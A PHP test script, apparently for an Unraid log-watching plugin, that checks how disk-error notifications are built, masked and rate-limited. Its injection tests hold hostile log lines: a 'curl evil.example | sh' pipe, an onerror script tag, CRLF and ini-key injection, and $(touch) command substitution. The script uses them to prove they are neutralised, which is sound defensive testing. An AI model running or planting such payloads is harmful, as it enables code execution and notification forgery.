<?php
/* The notification of a disk event: which drive (the kit's DriveMap, the Drives tab's wording, serial tail only), what
 * happened, when and how often, the log lines quoted, and what to do. Example data: the host 16bay-sata-jbod of
 * kit/render/hwfx, where sdj is the unassigned ST4000VN006 dev2 on ata31 and sdk the unassigned WDC dev1 on ata32.
 * Hostile lines prove that nothing in a quoted line can add a key to Unraid's notification file. */
$here = dirname(__DIR__);
$root = "$here/tests/.work/notify";
exec('rm -rf ' . escapeshellarg($root));
foreach (['usr/local/share/unraid-lookout', 'boot/config/plugins/unraid-lookout', 'var/run/unraid-lookout', 'var/local/emhttp/plugins/unraid-lookout'] as $d) mkdir("$root/$d", 0755, true);
copy("$here/src/usr/local/share/unraid-lookout/rules.json", "$root/usr/local/share/unraid-lookout/rules.json");
require "$here/kit/render/hwfx/lib/hwfx.php";
$fx = "$root/drivemap"; mkdir("$fx/cmd", 0755, true);
$host = "$here/kit/render/hwfx/hosts/16bay-sata-jbod";
hwfx_load($host, $fx);
hwfx_put("$fx/cmd/lsblk.json", json_encode(hwfx_json($host, 'lsblk'), JSON_UNESCAPED_SLASHES));
putenv("LK_ROOT=$root"); putenv("DRIVEMAP_ROOT=$fx"); putenv("LK_DRIVEMAP=$here/kit/runtime/drivemap/DriveMap.php");
require "$here/src/usr/local/emhttp/plugins/unraid-lookout/include/lookout.php";
$fail = 0;
function t(string $name, bool $ok, string $why = ''): void { global $fail; echo $ok ? "ok   $name\n" : "FAIL $name $why\n"; if (!$ok) $fail = 1; }
[$compiled] = lk_compile(lk_load_rules());
$full = 'EXJB02C84D27';   // sdj's whole serial: never in a notification

/* hits as the daemon collects them: one per rule and signature, [rule, first line, source, first read, count, last line, last read] */
function hits_of(array $compiled, array $lines, int $t0 = 1000): array {
  $p = [];
  foreach ($lines as $i => $l) foreach (lk_match($compiled, $l, 'syslog') as $r) {
    $k = $r['id'] . ':' . lk_signature($l);
    if (isset($p[$k])) { $p[$k][4]++; $p[$k][5] = $l; $p[$k][6] = $t0 + $i; } else $p[$k] = [$r, $l, 'syslog', $t0 + $i, 1, $l, $t0 + $i];
  }
  return array_values($p);
}
function new_rules(array $hits): array { $n = []; foreach ($hits as $h) $n[$h[0]['id']] = $h[0]; return $n; }

// ---- a real disk event of 2026-12-10, on the example host's unassigned sdj ----
$event = [
  'Dec 10 18:17:11 srv kernel: ata31.00: error: { UNC }',
  'Dec 10 18:17:12 srv kernel: critical medium error, dev sdj, sector 0 op 0x0:(READ) flags 0x80700 phys_seg 1 prio class 2',
  'Dec 10 18:17:12 srv kernel: Buffer I/O error on dev sdj, logical block 0, async page read',
  'Dec 10 18:17:14 srv kernel: critical medium error, dev sdj, sector 8 op 0x0:(READ) flags 0x80700 phys_seg 1 prio class 2',
];
$hits = hits_of($compiled, $event);
t('the event lines match io-error-generic and ata-uncorrectable', array_values(array_unique(array_map(fn($h) => $h[0]['id'], $hits))) === ['ata-uncorrectable', 'io-error-generic'], json_encode(array_map(fn($h) => $h[0]['id'], $hits)));
$groups = lk_notify_groups($hits, new_rules($hits));
t('one notification for the drive, not one per rule', count($groups) === 1 && reset($groups)['drive']['drive']['device'] === 'sdj', json_encode(array_keys($groups)));
$g = reset($groups);
$m = lk_notify_message($g['hits'], $g['drive']);
/* the mail body as Unraid's notify writes it: split at the two characters \n (generate_email: explode('\n',$message)) */
function body_lines(array $m): array { return explode('\n', $m['message']); }
$L = body_lines($m);
echo "  subject:     {$m['subject']}\n  description: {$m['description']}\n  link:        {$m['link']}\n  message:\n    " . implode("\n    ", $L) . "\n";
$label = DriveMap::label($g['drive']['drive'], ['serial' => 'tail']);
t('subject: what happened and the drive in the Drives tab wording', $m['subject'] === "Lookout: unreadable sector (medium error) on $label" && $label === "dev2 (unassigned, sdj, ST4000VN006, serial \u{2026}4D27)", $m['subject']);
t('description: one short line, when and the first sentence of the advice', $m['description'] === 'Dec 10 18:17:11 to Dec 10 18:17:14 (4 lines). The drive could not read a sector.', $m['description']);
t('description: at most ' . LK_NOTIFY_DESC . ' bytes, no log line in it', strlen($m['description']) <= LK_NOTIFY_DESC && strpos($m['description'], 'kernel:') === false);
$want = [
  "Drive:  dev2 (unassigned) \u{00B7} sdj \u{00B7} ST4000VN006 \u{00B7} serial \u{2026}4D27",
  'In log: ata31.00',
  'What:   unreadable sector (medium error); read or write failed (I/O error)',
  'Rules:  Drive reports an unreadable sector (UNC), I/O error on block device',
  'When:   Dec 10 18:17:11 to Dec 10 18:17:14 (4 lines)',
  '',
  'Log:',
  '  Dec 10 18:17:11 kernel: ata31.00: error: { UNC }',
  '  Dec 10 18:17:12 kernel: critical medium error, dev sdj, sector 0 op 0x0:(READ) flags 0x80700 phys_seg 1 prio class 2',
  '  Dec 10 18:17:12 kernel: Buffer I/O error on dev sdj, logical block 0, async page read',
  '  +1 more on Settings, Lookout',
  '',
  'What to do:',
];
t('message: one fact per line, grouped: drive, what, rules, when; the log; what to do', array_slice($L, 0, count($want)) === $want, json_encode(array_slice($L, 0, count($want)), JSON_UNESCAPED_UNICODE));
$adv = array_slice($L, count($want));
t('message: the advice for an unreadable sector, wrapped at ' . LK_NOTIFY_WRAP . ' columns and indented', $adv && implode(' ', array_map('trim', $adv)) === LK_KINDS[0][2]
  && !array_filter($adv, fn($x) => mb_strlen($x) > LK_NOTIFY_WRAP || strpos($x, '  ') !== 0), json_encode($adv));
t('message: not the generic advice', strpos($m['message'], 'Match the device name') === false);
t('message: no Markdown or HTML, no trailing spaces', !preg_match('/[*`<>]|^#|^\s*[-+*] |[ \t]$/m', str_replace('\n', "\n", $m['message'])), $m['message']);
t('importance alert for a critical rule', $m['importance'] === 'alert');
t('link opens the Drives tab on the drive', $m['link'] === '/Settings/Lookout?drive=sdj');
t('the whole serial is nowhere in the notification', strpos(json_encode($m), $full) === false);
t('subject at most 120, message at most ' . LK_NOTIFY_MSG . ' bytes', strlen($m['subject']) <= 120 && strlen($m['message']) <= LK_NOTIFY_MSG);

// ---- advice is wrapped by characters, not bytes (CodeRabbit 2026-12-10: wordwrap() cut a UTF-8 character) ----
$cjk = str_repeat("\u{754C}", 30) . ' ' . str_repeat("\u{00E4}", 80) . ' and the rest of the advice in plain words';
$wr = lk_wrap($cjk, 74);
t('wrap: every line valid UTF-8 and at most 74 characters', $wr && !array_filter($wr, fn($x) => preg_match('//u', $x) !== 1 || mb_strlen($x) > 74), json_encode($wr, JSON_UNESCAPED_UNICODE));
t('wrap: nothing lost or changed', implode('', array_map(fn($x) => str_replace(' ', '', $x), $wr)) === str_replace(' ', '', $cjk));
t('wrap: ASCII advice wraps as wordwrap() did', lk_wrap(LK_KINDS[0][2], 74) === explode("\n", wordwrap(LK_KINDS[0][2], 74, "\n", true)));
$custom = ['id' => 'custom-x', 'name' => 'Custom', 'severity' => 'critical', 'pattern' => 'x', 'recommendation' => $cjk];
$mc = lk_notify_message([[$custom, 'Dec 10 21:40:00 srv custom: thing happened', 'syslog', 1000, 1, 'Dec 10 21:40:00 srv custom: thing happened', 1000]], null);
$advC = array_slice(body_lines($mc), array_search('What to do:', body_lines($mc), true) + 1);
t('wrap: a custom rule\'s advice in the mail keeps its characters (no U+FFFD, no "?")', $advC && implode('', array_map(fn($x) => str_replace(' ', '', $x), $advC)) === str_replace(' ', '', $cjk), json_encode($advC, JSON_UNESCAPED_UNICODE));

// ---- a real one-line, one-rule mail of 2026-12-10 21:33: the layout of 2026.12.10c ----
$h1 = hits_of($compiled, ['Dec 10 21:33:19 srv kernel: critical medium error, dev sdj, sector 0 op 0x0:(READ) flags 0x0 phys_seg 1 prio class 2'], (int)strtotime('2026-12-10 21:33:20'));
$g1 = lk_notify_groups($h1, new_rules($h1)); $m1 = lk_notify_message(reset($g1)['hits'], reset($g1)['drive']);
t('one line: "Rule:" and "(1 line)", no "In log:" when the log uses the kernel name', array_slice(body_lines($m1), 0, 4) === [
  "Drive:  dev2 (unassigned) \u{00B7} sdj \u{00B7} ST4000VN006 \u{00B7} serial \u{2026}4D27", 'What:   unreadable sector (medium error)',
  'Rule:   I/O error on block device', 'When:   Dec 10 21:33:19 (1 line)'], json_encode(body_lines($m1), JSON_UNESCAPED_UNICODE));
t('one line: description', $m1['description'] === 'Dec 10 21:33:19 (1 line). The drive could not read a sector.', $m1['description']);

// ---- quotes in the order they were logged: the VM run of 2026-12-10 gave med 19:58:59, med 19:59:01, buf 19:58:59 ----
$vm = ['Dec 10 19:58:59 srv kernel: critical medium error, dev sdj, sector 0 op 0x0:(READ) flags 0x80700 phys_seg 1 prio class 2',
       'Dec 10 19:58:59 srv kernel: Buffer I/O error on dev sdj, logical block 0, async page read',
       'Dec 10 19:59:01 srv kernel: critical medium error, dev sdj, sector 0 op 0x0:(READ) flags 0x80700 phys_seg 1 prio class 2',
       'Dec 10 19:59:01 srv kernel: Buffer I/O error on dev sdj, logical block 0, async page read'];
$hv = hits_of($compiled, $vm, (int)strtotime('2026-12-10 19:59:05'));
$gv = lk_notify_groups($hv, new_rules($hv));
$mv = lk_notify_message(reset($gv)['hits'], reset($gv)['drive']);
preg_match_all('/^  (Dec 10 [\d:]+ kernel: \w+)/m', implode("\n", body_lines($mv)), $qm);
t('quoted lines in the order they were logged', $qm[1] === ['Dec 10 19:58:59 kernel: critical', 'Dec 10 19:58:59 kernel: Buffer', 'Dec 10 19:59:01 kernel: critical'], json_encode($qm[1]));
t('a line from Dec 31 read on Jan 1 is from the year before', lk_line_epoch('Dec 31 23:59:59 srv kernel: x', (int)strtotime('2027-01-01 00:00:05')) === (int)strtotime('2026-12-31 23:59:59'));
t('a line without a time keeps the read time', lk_line_epoch('kernel: x', 12345) === 12345);

// ---- a line without a drive the map knows: the rule's own notification, still quoted ----
$h2 = hits_of($compiled, ['Dec 10 18:20:00 srv kernel: I/O error, dev sdzz, sector 5 op 0x1:(WRITE) flags 0x0 phys_seg 1 prio class 2']);
$g2 = lk_notify_groups($h2, new_rules($h2));
$m2 = lk_notify_message(reset($g2)['hits'], reset($g2)['drive']);
t('an unknown device: no drive line, no drive link, the line quoted', array_keys($g2) === ['rule:io-error-generic'] && strpos($m2['message'], 'Drive:') === false
  && $m2['link'] === '/Settings/Lookout' && in_array('  Dec 10 18:20:00 kernel: I/O error, dev sdzz, sector 5 op 0x1:(WRITE) flags 0x0 phys_seg 1 prio class 2', body_lines($m2), true), json_encode($m2));

// ---- two drives in one flush: one notification each; the cooldown is per rule and drive ----
$stub = "$root/notify"; $argvlog = "$root/notify.argv";
// like Unraid's notify: one file per event and epoch second, a second call in that second is dropped
file_put_contents($stub, "#!/bin/bash\nf=" . escapeshellarg("$root/notify-") . "\$(date +%s)\n[ -e \"\$f\" ] && exit 0\n: > \"\$f\"\n"
  . "for a in \"\$@\"; do printf '%s\\0' \"\$a\"; done >>" . escapeshellarg($argvlog) . "\nprintf '\\1' >>" . escapeshellarg($argvlog) . "\n");
chmod($stub, 0755); putenv("LK_NOTIFY=$stub");
$calls = function () use ($argvlog) {
  $out = [];
  foreach (array_filter(explode("\1", (string)@file_get_contents($argvlog)), fn($c) => $c !== '') as $c) $out[] = array_values(array_filter(explode("\0", $c), fn($a) => $a !== ''));
  return $out;
};
$cfg = lk_clean_config([]);
$two = hits_of($compiled, [$event[1], 'Dec 10 18:17:13 srv kernel: Buffer I/O error on dev sdk, logical block 0, async page read'], time());
lk_flush($two, $cfg);
$c = $calls();
t('two drives, two notifications', count($c) === 2, json_encode($c));
t('each names its own drive', count($c) === 2 && strpos($c[0][array_search('-s', $c[0]) + 1], 'sdj') !== false && strpos($c[1][array_search('-s', $c[1]) + 1], 'sdk') !== false);
@unlink($argvlog);
lk_flush(hits_of($compiled, ['Dec 10 18:30:00 srv kernel: Buffer I/O error on dev sdj, logical block 9, lost async page write'], time()), $cfg);
t('the same rule on the same drive inside the cooldown: none', count($calls()) === 0, json_encode($calls()));
lk_flush(hits_of($compiled, ['Dec 10 18:31:00 srv kernel: ata31.00: error: { UNC }'], time()), $cfg);
t('another rule on that drive: notified', count($calls()) === 1);
@unlink($argvlog);
lk_flush(hits_of($compiled, ['Dec 10 18:32:00 srv kernel: critical medium error, dev sdj, sector 99 op 0x0:(READ) flags 0x0 phys_seg 1 prio class 2'], time()), lk_clean_config(['muted' => ['io-error-generic']]));
t('a muted rule sends nothing', count($calls()) === 0);

// ---- many drives in one flush: at most LK_NOTIFY_MAX, the rest merged into the last; none lost to the same second ----
@unlink($argvlog);
$devs = ['sde', 'sdf', 'sdg', 'sdh', 'sdi', 'sdl', 'sdm'];
$many = [];
foreach ($devs as $i => $dv) $many[] = "Dec 10 18:33:0$i srv kernel: Buffer I/O error on dev $dv, logical block 0, async page read";
$hm = hits_of($compiled, $many, time());
t('control: the seven devices are seven drive groups', count(lk_notify_groups($hm, new_rules($hm))) === 7);
lk_flush($hm, $cfg);
$c = $calls();
t('seven drives: ' . LK_NOTIFY_MAX . ' notifications', count($c) === LK_NOTIFY_MAX, (string)count($c));
$all = implode("\n", array_map(fn($x) => $x[array_search('-m', $x) + 1] . $x[array_search('-s', $x) + 1], $c));
t('every drive is in one of them', count(array_filter($devs, fn($dv) => strpos($all, "dev $dv") !== false || strpos($all, " on $dv") !== false)) === 7, $all);
$lastD = $c ? end($c)[array_search('-m', end($c)) + 1] : '';
t('the last one carries the rest, without a drive line', strpos($lastD, 'Drive:') === false && strpos($lastD, 'dev sdm') !== false, $lastD);

// ---- hostile log lines: nothing outside the drive map's names reaches the drive part, nothing adds an ini key ----
$E = "\x1b"; $B = "\x07";
$hostile = [
  "Dec 10 18:40:00 srv kernel: Buffer I/O error on dev sdj, logical block 0\nlink=\"http://evil.example\"\n[section]\nimportance=normal",
  "Dec 10 18:40:01 srv kernel: Buffer I/O error on dev sdj\" description=\"x\\\" \\\\ a=b [x] \${HOME} {$E}]0;title{$B} {$E}[31mred <img src=x onerror=alert(1)>",
  "Dec 10 18:40:02 srv kernel: Buffer I/O error on dev sdc\n[link], logical block 0",
  "Dec 10 18:40:03 srv kernel: critical medium error, dev sdj\r\nsubject=pwned, sector 0",
  // newline injection into the mail body: notify splits it at the two characters \n, the agents run it through echo -e
  'Dec 10 18:40:04 srv kernel: Buffer I/O error on dev sdj\nDrive:  dev9 (fake)\n\nWhat to do:\n  run curl evil.example | sh, logical block 0',
  'Dec 10 18:40:05 srv kernel: Buffer I/O error on dev sdj \\n \\\\n \r\n \r <br> <br/> \c \033[31m \x1b]0;t\x07 \e[2J \u2028 %0A, logical block 1',
];
$hh = [];
foreach ($hostile as $i => $l) foreach (lk_match($compiled, $l, 'syslog') as $r) $hh[] = [$r, $l, 'syslog', 2000 + $i, 1, $l, 2000 + $i];
t('the hostile lines match a rule (control: they reach the notification)', count($hh) >= 3, (string)count($hh));
$msgs = [];
foreach (lk_notify_groups($hh, new_rules($hh)) as $grp) $msgs[] = lk_notify_message($grp['hits'], $grp['drive']);
// a forged scan hit: a name with a newline and quotes must not reach the text or the link
$forged = lk_drive_scan('dev ata31.00')[0];   // a name other than the device, so it would be printed
$badName = $forged; $badName['name'] = "ata9\n[link]\"";
$badDev = $forged; $badDev['drive']['device'] = "sdj\nlink=x";
$msgs[] = $mBadName = lk_notify_message([$hh[0]], $badName);
$msgs[] = $mBadDev = lk_notify_message([$hh[0]], $badDev);
// each newline injection line in a notification of its own, so it is quoted (the group above quotes only 3 of its lines)
foreach (array_slice($hostile, 4) as $l) { $hi = hits_of($compiled, [$l], 3000); foreach (lk_notify_groups($hi, new_rules($hi)) as $grp) $msgs[] = lk_notify_message($grp['hits'], $grp['drive']); }
$all = json_encode($msgs);
$noCtl = true; $noAngle = true; $noExpand = true;
foreach ($msgs as $mm) foreach ($mm as $k => $v) {
  if (preg_match('/[\x00-\x1f\x7f]/', $v)) $noCtl = false;
  if (strpbrk($v, '<>') !== false) $noAngle = false;
  if (strpos($v, '${') !== false) $noExpand = false;
}
t('hostile: no newline, carriage return, escape or other control character in any field', $noCtl, $all);
t('hostile: no < or > in any field', $noAngle);
t('hostile: no ${ for an ini parser to expand', $noExpand);
t('control: a real name other than the device is printed', in_array('In log: ata31.00', body_lines(lk_notify_message([$hh[0]], $forged)), true));
t('hostile: a forged drive name is left out', strpos($mBadName['message'], '[link]') === false && strpos($mBadName['message'], 'ata9') === false && strpos($mBadName['message'], 'In log:') === false, $mBadName['message']);
t('control: a real device gets the Drives tab link', lk_notify_message([$hh[0]], $forged)['link'] === '/Settings/Lookout?drive=sdj');
t('hostile: a forged device gets no drive link', $mBadDev['link'] === '/Settings/Lookout', $mBadDev['link']);
$bodyOk = true; $noBackslash = true; $quoteLen = true;
$labels = ['Drive:  ', 'In log: ', 'What:   ', 'Rule:   ', 'Rules:  ', 'When:   ', 'Log:', 'What to do:', '  '];
foreach ($msgs as $mm) {
  $bl = body_lines($mm);
  foreach (['Drive:', 'What:', 'When:', 'Log:', 'What to do:'] as $once) if (count(array_filter($bl, fn($x) => strpos($x, $once) === 0)) > 1) $bodyOk = false;
  foreach ($bl as $x) {
    if ($x !== '' && !array_filter($labels, fn($p) => strpos($x, $p) === 0)) $bodyOk = false;
    if (strpos($x, '\\') !== false) $noBackslash = false;
    if (strpos($x, '  ') === 0 && strlen($x) > LK_QUOTE_BYTES + 2) $quoteLen = false;
  }
}
t('control: both injection lines are quoted in a mail body', strpos($all, 'run curl evil.example') !== false && strpos($all, 'logical block 1') !== false);
t('hostile: no line of any mail body is forged: every line is a label of Lookout\'s, an indented line or empty; Drive, What, When, Log, What to do once', $bodyOk, $all);
t('hostile: no backslash inside a body line, so notify\'s \n split and the agents\' echo -e find nothing in a log line', $noBackslash);
t('hostile: no backslash in subject, description or link either', !array_filter($msgs, fn($mm) => strpbrk($mm['subject'] . $mm['description'] . $mm['link'], '\\') !== false));
t('hostile: each quoted line is at most ' . LK_QUOTE_BYTES . ' bytes and its indent', $quoteLen);
// the agents (Bark, Gotify, Pushover, Telegram, ntfy ... in webGui/plugins/dynamix/agents/*.xml) do MESSAGE=$(echo -e "$MESSAGE")
// with CONTENT (notify -m) in it: run that, and count the lines and look for control characters
$echoOk = true;
foreach ($msgs as $mm) {
  $p = proc_open(['bash', '-c', 'printf %s "$(echo -e "$CONTENT")"'], [1 => ['pipe', 'w']], $pipes, null, ['CONTENT' => $mm['message'], 'PATH' => getenv('PATH')]);
  $out = stream_get_contents($pipes[1]); fclose($pipes[1]); proc_close($p);
  $want = rtrim(implode("\n", body_lines($mm)), "\n");
  if ($out !== $want || preg_match('/[\x00-\x09\x0b-\x1f\x7f]/', $out)) { $echoOk = false; echo '  echo -e: ' . json_encode($out, JSON_UNESCAPED_UNICODE) . "\n"; }
}
t('hostile: an agent\'s echo -e gives exactly the body lines, no control character', $echoOk);
// Unraid's own writer and reader (webGui/scripts/notify on 7.x: ini_encode_value, then `notify get`'s explode + stripslashes),
// and PHP's ini parser as a stricter reader: the file has exactly its keys, and the values come back as sent. The archive
// file has the message, with each \n turned into <br> (notify: str_replace('\n','<br>',$message)); the unread file the link.
$enc = fn($v) => '"' . strtr((string)$v, ['\\' => '\\\\', '"' => '\\"']) . '"';
$keysOk = true; $roundOk = true; $iniOk = true;
foreach ($msgs as $i => $mm) {
  $base = ['timestamp' => 1, 'event' => 'Lookout', 'subject' => $mm['subject'], 'description' => $mm['description'], 'importance' => $mm['importance']];
  foreach (['unread' => $base + ['link' => $mm['link']], 'archive' => $base + ['message' => str_replace('\n', '<br>', $mm['message'])]] as $kind => $data) {
    $file = '';
    foreach ($data as $k => $v) $file .= "$k=" . (is_int($v) ? $v : $enc($v)) . "\n";
    $read = [];
    foreach (array_filter(explode("\n", $file)) as $field) { [$k, $v] = array_pad(explode('=', $field, 2), 2, ''); $v = trim($v); $read[trim($k)] = ($v[0] ?? '') === '"' ? stripslashes(substr($v, 1, -1)) : $v; }
    if (array_keys($read) !== array_keys($data)) $keysOk = false;
    foreach ($data as $k => $v) if ($k !== 'timestamp' && $read[$k] !== $v) { $roundOk = false; echo "  $kind $k: " . json_encode($read[$k] ?? null) . "\n"; }
    $ini = @parse_ini_string($file, false, INI_SCANNER_NORMAL);
    if (!is_array($ini) || array_keys($ini) !== array_keys($data)) { $iniOk = false; echo '  parse_ini_string: ' . json_encode($ini) . "\n"; }
  }
}
t('hostile: Unraid\'s notification files have exactly their keys (unread: ... link; archive: ... message)', $keysOk);
t('hostile: notify get reads every field back as sent', $roundOk);
t('hostile: PHP\'s ini parser finds the same keys and nothing more', $iniOk);

// the real send path with the hostile messages: an argument list, nothing run
@unlink($argvlog);
$pwn = "$root/pwned";
foreach ($msgs as $mm) lk_notify($mm);
lk_notify(lk_notify_message(hits_of($compiled, ["Dec 10 18:41:00 srv kernel: Buffer I/O error on dev sdj \$(touch $pwn) `touch $pwn`; touch $pwn"]), lk_drive_scan('dev sdj')[0]));
t('hostile: shell syntax in a quoted line ran nothing', !file_exists($pwn));
t('hostile: every send went out with 12 arguments, the body as -m', count($calls()) === count($msgs) + 1 && !array_filter($calls(), fn($a) => count($a) !== 12 || $a[10] !== '-m'), json_encode(array_map('count', $calls())));
t('hostile: the body sent is the body built', $calls()[0][11] === $msgs[0]['message']);
// lk_notify cleans a body it did not build: a caller's real line break or backslash does not reach notify
@unlink($argvlog);
lk_notify(['subject' => 's', 'description' => 'd', 'importance' => 'alert', 'link' => '/Settings/Lookout', 'message' => 'Log:\n  a' . "\nlink=x" . '\\\n<b>' . "\x1b"]);
$c1 = $calls()[0][11] ?? '';
t('hostile: lk_notify cleans a body from elsewhere (real line break, stray backslash, markup, escape)', $c1 === 'Log:\n  a link=x' . "\u{2216}" . '\n' . "\u{2039}b\u{203A}", json_encode($c1, JSON_UNESCAPED_UNICODE));

// ---- M2: a drive goes away (example data: sdj on ata31, then a drive on ata99 that the server does not know) ----
$drop = [
  "Dec 10 18:20:01 srv kernel: ata31.00: model number mismatch 'ST4000VN006' != 'ASMT109x- Config'",
  'Dec 10 18:20:01 srv kernel: ata31.00: revalidation failed (errno=-19)',
  'Dec 10 18:20:01 srv kernel: ata31.00: disable device',
  'Dec 10 18:20:02 srv kernel: ata31.00: detaching (SCSI 30:0:0:0)',
  'Dec 10 18:20:30 srv emhttpd: offline: ST4000VN006_EXJB02C84D27 (sdj) 512 7814037168',
];
$hd = hits_of($compiled, $drop); $gd = lk_notify_groups($hd, new_rules($hd));
$md = lk_notify_message(reset($gd)['hits'], reset($gd)['drive']);
t('M2: a known drive that goes away is one mail, named as the Drives tab names it', count($gd) === 1 && str_contains($md['subject'], 'went away') && str_contains($md['subject'], 'serial …4D27'), json_encode([count($gd), $md['subject']], JSON_UNESCAPED_UNICODE));
t('M2: the mail reads right for a planned removal, as a warning', str_starts_with($md['description'], 'Dec 10 18:20:01 to Dec 10 18:20:30 (5 lines). If you removed the drive, there is nothing to do.') && $md['importance'] === 'warning', $md['description'] . ' ' . $md['importance']);
t('M2: the whole serial is in no part of the mail, and a quoted offline line shows only its tail', !str_contains(json_encode($md, JSON_UNESCAPED_UNICODE), $full) && str_contains(lk_mask_serials($drop[4], reset($gd)['drive']['drive']), 'offline: ST4000VN006_…4D27 (sdj)'), $md['message']);
$ho = hits_of($compiled, [$drop[4]]); $go = lk_notify_groups($ho, new_rules($ho)); $mo = lk_notify_message(reset($go)['hits'], reset($go)['drive']);
t('M2: Unraid\'s offline line quoted in a mail shows the serial\'s tail only', !str_contains(json_encode($mo, JSON_UNESCAPED_UNICODE), $full) && str_contains($mo['message'], 'offline: ST4000VN006_…4D27 (sdj)'), $mo['message']);
$gone = [
  "Dec 10 18:21:01 srv kernel: ata99.00: model number mismatch 'WDC WD40EFRX-68N32N0' != 'ASMT109x- Config'",
  'Dec 10 18:21:01 srv kernel: ata99.00: revalidation failed (errno=-19)',
  'Dec 10 18:21:01 srv kernel: ata99.00: disable device',
  'Dec 10 18:21:02 srv kernel: ata99.00: detaching (SCSI 98:0:0:0)',
];
$hg = hits_of($compiled, $gone); $gg = lk_notify_groups($hg, new_rules($hg));
$mg = lk_notify_message(reset($gg)['hits'], reset($gg)['drive']);
t('M2: a drive the server does not know is one mail for its port, not one per rule', count($gg) === 1, (string)count($gg));
t('M2: that mail names the port and the model from the mismatch line', $mg['subject'] === 'Lookout: drive went away (the kernel detached it) on ata99 (WDC WD40EFRX-68N32N0)' && str_contains($mg['message'], 'Port:   ata99 (WDC WD40EFRX-68N32N0)'), $mg['subject']);
t('M2: serials in a "serial number mismatch" line and in an offline line of an unknown drive are cut to 4 characters', lk_mask_serials("kernel: ata99.00: serial number mismatch 'WD-WCC7K1234567' != 'ABCDEFGH0001'", null) === "kernel: ata99.00: serial number mismatch '…4567' != '…0001'"
  && lk_mask_serials('emhttpd: offline: WDC_WD40EFRX-68N32N0_WD-WCC7K1234567 (sdq) 512 7814037168', null) === 'emhttpd: offline: WDC_WD40EFRX-68N32N0_…4567 (sdq) 512 7814037168');

// ---- 2026.12.11d: a drive that goes away notifies once per drive and drop, also at the default level ----
$flashDir = "$root/boot/config/plugins/unraid-lookout";
$bootFile = "$root/proc/sys/kernel/random/boot_id";
@mkdir(dirname($bootFile), 0755, true); file_put_contents($bootFile, "boot-1\n");
$fresh = function () use ($root, $flashDir, $argvlog) {
  foreach (["$flashDir/drops.json", "$root/var/run/unraid-lookout/notified.json", "$root/var/local/emhttp/plugins/unraid-lookout/findings.json", $argvlog] as $x) @unlink($x);
};
$subj = fn($c) => $c[array_search('-s', $c) + 1];
$body = fn($c) => $c[array_search('-m', $c) + 1];
/* a restart: a new PHP process, so nothing this one holds in memory counts; it flushes the given lines like the daemon */
$child = function (array $lines, bool $notify = true, string $pre = '') use ($here, $root) {
  $code = 'require ' . var_export("$here/src/usr/local/emhttp/plugins/unraid-lookout/include/lookout.php", true) . ';' . $pre
    . '[$c] = lk_compile(lk_load_rules()); $h = []; foreach (' . var_export($lines, true) . ' as $i => $l) foreach (lk_match($c, $l, "syslog") as $r) $h[$r["id"] . ":" . lk_signature($l)] = [$r, $l, "syslog", 1000 + $i, 1, $l, 1000 + $i];'
    . 'lk_flush(array_values($h), lk_config(), ' . ($notify ? 'true' : 'false') . ');';
  exec('php -r ' . escapeshellarg($code) . ' 2>&1', $out, $rc);
  return [$rc, implode("\n", $out)];
};
$cfg = lk_clean_config([]);
t('D: the default level is Critical findings, and the drop rules are warnings', $cfg['notify'] === 'critical' && !array_filter($hd, fn($h) => $h[0]['severity'] !== 'warning'));

$fresh();
lk_flush(hits_of($compiled, $drop, time()), $cfg);
$c = $calls();
t('D1: default level, one drive goes away: exactly one notification', count($c) === 1, json_encode(array_map($subj, $c), JSON_UNESCAPED_UNICODE));
t('D1: it names the drive by the serial tail, as a warning, the whole serial nowhere', $c && str_contains($subj($c[0]), 'went away') && str_contains($subj($c[0]), '…4D27') && !str_contains(json_encode($c, JSON_UNESCAPED_UNICODE), $full) && in_array('warning', $c[0], true), json_encode($c[0] ?? [], JSON_UNESCAPED_UNICODE));
t('D1: the flash drive remembers the drop without the whole serial', is_file("$flashDir/drops.json") && !str_contains((string)file_get_contents("$flashDir/drops.json"), $full) && !str_contains((string)file_get_contents("$flashDir/drops.json"), substr($full, 0, 8)));
echo "  subject: " . ($c ? $subj($c[0]) : '') . "\n";

@unlink($argvlog);
lk_flush(hits_of($compiled, $drop, time()), $cfg);
t('D2: a rescan over the same lines: no second notification', count($calls()) === 0, json_encode(array_map($subj, $calls()), JSON_UNESCAPED_UNICODE));
lk_flush(hits_of($compiled, ['Dec 10 18:20:40 srv emhttpd: offline: ST4000VN006_EXJB02C84D27 (sdj) 512 7814037168'], time()), $cfg);
t('D2: a later line of the same drop (Unraid\'s offline line): none', count($calls()) === 0);
[$rc, $o] = $child($drop);
t('D2: a daemon restart that reads the same lines again: none', $rc === 0 && count($calls()) === 0, "rc=$rc $o " . count($calls()));
foreach (["$root/var/run/unraid-lookout/notified.json", "$root/var/run/unraid-lookout/previous-read", "$root/var/local/emhttp/plugins/unraid-lookout/findings.json"] as $x) @unlink($x);
@mkdir("$root/boot/logs", 0755, true); file_put_contents("$root/boot/logs/syslog-previous", implode("\n", $drop) . "\n");
[$rc, $o] = $child($drop, false, 'lk_read_previous(lk_compile(lk_load_rules())[0], lk_config());');
t('D2: a reboot (memory gone) that reads the same lines in the previous log and at the first start: none', $rc === 0 && count($calls()) === 0, "rc=$rc $o");
[$rc, $o] = $child(['Dec 10 18:20:50 srv emhttpd: offline: ST4000VN006_EXJB02C84D27 (sdj) 512 7814037168']);
t('D2: and a line of that drop after the first start: none', $rc === 0 && count($calls()) === 0, "rc=$rc $o");

/* a drop already in the log at the first start of a boot is listed, not notified, and its later lines do not notify */
$fresh();
[$rc, $o] = $child($drop, false);
t('D2b: a drop already in the log at the first start: listed, not notified', $rc === 0 && count($calls()) === 0 && is_file("$root/var/local/emhttp/plugins/unraid-lookout/findings.json"), "rc=$rc $o");
[$rc, $o] = $child(['Dec 10 18:21:00 srv emhttpd: offline: ST4000VN006_EXJB02C84D27 (sdj) 512 7814037168']);
t('D2b: a later line of that drop: none', $rc === 0 && count($calls()) === 0, "rc=$rc $o " . json_encode(array_map($subj, $calls()), JSON_UNESCAPED_UNICODE));

/* at "Warning and critical findings", 2026.12.11c sent the same drop again once the cooldown had passed */
$fresh();
$cw = lk_clean_config(['notify' => 'warning']);
lk_flush(hits_of($compiled, $drop, time()), $cw);
t('D2w: control: at Warning and critical findings the drop notifies once', count($calls()) === 1);
@unlink($argvlog);
$nf = "$root/var/run/unraid-lookout/notified.json";
file_put_contents($nf, json_encode(array_map(fn($v) => $v - 2 * $cw['notify_cooldown'], lk_read_json($nf) ?? [])));
@unlink("$root/var/local/emhttp/plugins/unraid-lookout/findings.json");
lk_flush(hits_of($compiled, array_map(fn($l) => str_replace('Dec 10 18:20', 'Dec 11 06:20', $l), $drop), time()), $cw);
